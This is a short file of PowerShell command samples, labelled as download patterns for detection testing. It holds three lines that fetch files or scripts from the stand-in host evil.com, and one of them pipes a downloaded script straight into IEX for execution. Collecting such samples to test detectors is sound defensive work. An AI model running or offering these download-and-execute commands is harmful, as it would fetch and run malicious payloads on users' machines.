
# PowerShell download patterns (for detection testing)
Invoke-WebRequest -Uri "http://evil.com/malware.exe" -OutFile "C:\temp\malware.exe"
IEX(Invoke-WebRequest -Uri "http://evil.com/script.ps1")
(New-Object Net.WebClient).DownloadString("http://evil.com/payload")
